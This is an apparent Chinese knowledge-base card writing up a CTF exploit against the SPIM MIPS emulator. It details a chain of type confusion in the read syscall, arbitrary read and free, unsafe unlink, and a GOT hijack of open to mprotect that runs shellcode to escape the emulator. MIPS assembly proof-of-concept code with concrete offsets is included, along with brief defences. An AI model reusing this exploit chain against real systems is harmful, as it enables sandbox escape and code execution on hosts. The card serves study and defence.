---
id: binary-pwn-sandbox-escape-spim-instruction-pointer-type-confusion-unlink-got-mprotect
title: SPIM 模拟器 read syscall 类型混淆写 instruction* 数组：伪造指令指针任意读、任意 free 后 unsafe unlink 改 k_data_seg，GOT 劫持 mprotect 执行 shellcode
type: scenario
domain: binary
path: binary/pwn/sandbox-escape
technique: spim-instruction-pointer-type-confusion-unlink-got-hijack
tags:
- spim
- mips
- emulator-escape
- type-confusion
- unsafe-unlink
- got-hijack
- mprotect
- ctf
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-11'
updated: '2026-12-11'
verification:
  verified_by: V1067
  verified_at: '2026-12-11T16:09:43+08:00'
  notes: 已对照原文 Pwn/broken_simulator 0x01-0x04 核对：read syscall 经 mem_reference 直写 text_seg（instruction**）、fake_inst 经 /proc/self/fd/0 写伪造指针、bad_mem_read ENCODING 任意读、bad_mem_write free_inst 任意 free、0x480/0x480/0x20 chunk unsafe unlink 改 k_data_seg、GOT open->mprotect(43200) 与 0x27058 偏移均与原文代码一致。
url: /docs/binary/pwn/sandbox-escape/binary-pwn-sandbox-escape-spim-instruction-pointer-type-confusion-unlink-got-mprotect/
draft: false
kb_aliases:
- broken_simulator
- SPIM 模拟器逃逸
- instruction* 类型混淆
- 任意地址 free 转任意写
- 无 lseek GOT 劫持 mprotect
---

## 一句话结论

SPIM 用 `instruction **text_seg` 存指令指针数组，而 `read` syscall 经 `mem_reference()` 把用户 MIPS 地址直接映射为宿主地址后 `read()` 写入 text/data 段——MIPS 侧可向 text 段写“伪造的 instruction 指针”，使 `bad_mem_read` 把任意地址内容按 `instruction->encoding` 读出（任意地址读）；`bad_mem_write` 对已有 instruction 先 `free` 再解码新指令，配合伪造指针得到任意地址 free；用 `/proc/self/fd/0`（MIPS 输入 memfd）作写入载体，在 `k_data_seg`（0x90000000 堆）伪造 0x480/0x480/0x20 三个 chunk 做 unsafe unlink，把 `k_data_seg` 改为 `&k_data_seg-24`、`k_data_top` 设为超大值，得到对模拟器内存的任意读写；随后劫持可写的 GOT：`open@got -> mprotect` 把 ELF 基址页改为 rwx 写入 shellcode，再把 `open@got -> ELF_BASE`，调 open syscall 即跳入 shellcode，逃逸模拟器。

## 原理

- **地址翻译与 read 直写**：`mem_reference(addr)` 把 MIPS 地址映射为宿主指针（TEXT/DATA/stack/K_TEXT/K_DATA 五个区间，越界即报错退出）；`READ_SYSCALL` 用 `read(fd, mem_reference(a1), a2)` 写入。`text_seg` 元素类型是 `instruction*`，因此向 text 段写 8 字节即可植入任意指针。
- **任意读**：`bad_mem_read(addr)` 取 `inst = text_seg[(addr-TEXT_BOT)>>2]` 并返回 `ENCODING(inst)`（`inst->encoding` 字段）。在目标地址 `addr-8` 处伪造 `instruction`（前 4 字节 opcode/字段，偏移 8 处为 encoding），按字读取 text 内存即读出该地址的值；递归可读宿主堆/栈指针内容。
- **任意 free**：`bad_mem_write` 写指令时若 `text_seg[i] != NULL` 会 `free_inst(text_seg[i])`。伪造指针指向目标地址后触发写，即对任意地址执行 free。
- **写入载体**：read syscall 需要文件；用 `/proc/self/fd/0`（题目的 memfd 输入）先 `write` 8 字节“要伪造的指针值”到文件，再 `open` 后 `read` 到 text 段目标槽位；`fd 1`（socket）也可作为变体。
- **unsafe unlink → 任意写**：`k_data_seg` 虚拟地址 0x90000000 指向可控堆块，`.bss` 保存 `mem_word *k_data_seg` 与 `k_data_top`。在堆上构造 chunk1(0x480, free)/chunk2(0x480, used)/chunk3(0x20)，chunk1 内伪造 `fd/bk`（bk 指向 `&k_data_seg-24` 一带），free chunk2 触发 unlink：`k_data_seg` 被写成 `&k_data_seg-24`，再把 `k_data_top` 写超大（全 1），之后对 0x90000000 的读写即落到 bss 附近，可改写任意宿主地址。
- **GOT 劫持 + mprotect**：SPIM 主程序 GOT 可写；先任意读得 ELF 基址（读 `/proc/self/maps` 并解析十六进制），利用 `mprotect` 与 `open` 在 libc 中的固定偏移差（本题 43200），把 `open@got` 改为 `mprotect`，调用 open syscall 使 ELF 基址页变 rwx；布局 shellcode 后再把 `open@got` 改回 ELF 基址，调 open 即执行 shellcode。SPIM 没有 lseek，所以布局流程较绕。
- **基址泄漏**：MIPS 32 位寄存器存 64 位宿主地址需两个寄存器（`/proc/self/maps` 读 12 字节，用 LUT 把 ASCII 十六进制转数值，32 位加法模拟 64 位，边界进位偶尔失败但成功率很高）。

## 触发条件

- 目标为 SPIM（或同类“解释器直接 read 进内部指针数组”的模拟器），read syscall 可写 text/data 段。
- MIPS 程序可打开 `/proc/self/fd/0` 或 fd 1 作为 read 源，且能在 text 段多个槽位写指针。
- 模拟器堆上 `k_data_seg` 指向的内存可由 MIPS 写入并构造 chunk 元数据（无堆保护/canary）。
- 宿主 GOT 可写（无 Full RELRO）或有其它可劫持函数指针。

## 利用步骤

1. 读 `/proc/self/maps` 泄漏 SPIM 基址（32 位 MIPS 用两个寄存器拼 64 位）。
2. 实现 `fake_inst(path, data8)`：把 8 字节“伪造 instruction 指针值”写入 `/proc/self/fd/0`，再从该文件 read 到 text 段目标槽位；随后按 `mem_reference` 语义读 `text_seg[(addr-TEXT_BOT)>>2]->encoding` 得到目标地址内容（任意读）。
3. 在 `k_data_seg` 堆构造 chunk1/chunk2/chunk3 与伪造 fd/bk，先任意读得到 chunk2 实际堆地址；伪造 chunk2 的指针并触发 `sw $0,0($a1)` 走入 `bad_mem_write` 的 `free_inst` 路径（任意 free），unlink 把 `k_data_seg` 指向 `&k_data_seg-24`，`k_data_top` 写 0xFFFFFFFF。
4. 用任意写改 `open@got` 低位偏移为 `mprotect`（open 与 mprotect 在 libc 的固定差值 43200），`open(ELF_BASE, 0xb000, 7)` 把基址页改 rwx。
5. 向 ELF_BASE 布局 shellcode，再把 `open@got` 写回 ELF_BASE，调用 open syscall 跳入 shellcode；在宿主侧完成沙箱逃逸（见同文 SCM_RIGHTS chroot 逃逸卡）。

## PoC

```asm
# fake_inst: precond sp=path, sp-8=data; postcond a1=fake_inst_vaddr
fake_inst:
    move $a0,$sp ; li $a1,577 ; li $a2,448 ; li $v0,13 ; syscall   # open(path,O_WRONLY|O_CREAT|O_TRUNC)
    move $a0,$v0 ; addiu $a1,$sp,-8 ; li $a2,8 ; li $v0,15 ; syscall  # write 8B 伪造指针值
    li $v0,16 ; syscall
    move $a0,$sp ; li $a1,0 ; li $v0,13 ; syscall                  # reopen
    move $a0,$v0 ; li $a1,0x400000 ; li $v0,14 ; syscall           # read 到 text 槽位
    li $v0,16 ; syscall ; jr $ra

# unlink 触发（k_data_seg=0x90000000 堆）
    li $t8,0x90000000
    li $a1,0x481 ; sw $a1,8($t8)          # chunk1 size
    li $a1,186144 ; addu $a2,$s1,$a1 ; sw $a2,16($t8) ; sw $s0,20($t8)  # fd
    addiu $a2,$a2,8 ; sw $a2,24($t8) ; sw $s0,28($t8)                   # bk -> &k_data_seg-16
    li $a1,0x480 ; sw $a1,0x480($t8) ; sw $a1,0x488($t8)                # chunk2
    li $a1,0x21 ; sw $a1,0x908($t8) ; sw $a1,0x928($t8)                 # chunk3
    # free(chunk2) -> unlink：k_data_seg = &k_data_seg-24

# GOT 劫持
    li $t0,0x27058 ; addu $t1,$t0,$t8 ; lw $t2,0($t1)   # open@got
    li $t0,43200 ; addu $t2,$t2,$t0 ; sw $t2,0($t1)     # -> mprotect
    move $a0,$t8 ; li $a1,0xb000 ; li $a2,7 ; li $v0,13 ; syscall  # mprotect(ELF_BASE,rwx)
    # 布局 shellcode 后: sw $s1,0($t1); sw $s0,4($t1); li $v0,13; syscall
```

## 变体与关联

- 同文沙箱逃逸：SCM_RIGHTS 传 cwd fd 跨 chroot（另卡）。
- 变体：read 可写 text 段的模拟器都可尝试“伪造指令指针 → 任意读写”；无 lseek 时用 memfd/socket 辅助。
- GOT 劫持 mprotect→写入→跳转是“无 exec 但 GOT 可写”环境的通用收尾。
- 边界：原文为 CTF（confidence medium），偏移与 GOT 位置按具体 SPIM 构建；宿主 64 位下 32 位加法模拟的进位缺陷导致基址恢复偶发失败。

## 检测与防御

- 模拟器：`read` 目标为 text/data 段时应按字节缓冲写入而非直接 `mem_reference` 直写；text_seg 元素不得由用户可控数据直接构成指针；指令释放路径做断言（指针必须来自解码器）。
- 宿主：Full RELRO/BIND_NOW、堆保护（safe-linking）、限制 `/proc/self/maps` 与 memfd/socket 访问。
- 检测：模拟器进程内出现对 text 段的非常规写入与 GOT 区间写；mprotect(RWX) 调用。
